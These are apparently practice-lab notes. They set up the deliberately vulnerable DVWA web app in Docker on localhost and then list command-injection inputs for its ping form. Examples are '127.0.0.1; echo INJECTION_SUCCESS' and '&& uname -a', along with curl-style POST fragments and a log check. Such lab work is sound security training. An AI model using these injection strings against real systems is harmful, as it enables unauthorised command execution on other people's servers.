// sudo apt update
// sudo apt install -y docker.io
// sudo systemctl enable --now docker
// sudo usermod -aG docker $USER
// sudo docker run --rm -d --name dvwa -p 8080:80 vulnerables/web-dvwa
// sudo docker ps


////http://127.0.0.1:8080 (open) 
// 127.0.0.1 
// 127.0.0.1; echo INJECTION_SUCCESS
// 127.0.0.1 && uname -a
// 127.0.0.1; ping -c 2 127.0.0.1



//  --data-raw 'ip=127.0.0.1&Submit=Submit'
//  --data-raw 'ip=127.0.0.1; echo INJECTION_SUCCESS&Submit=Submit'
//  2>/dev/null | grep -C2 INJECTION_SUCCESS || echo "marker not found"
//  sudo docker exec -it dvwa bash -lc 'tail -n 120 /var/log/apache2/access.log'

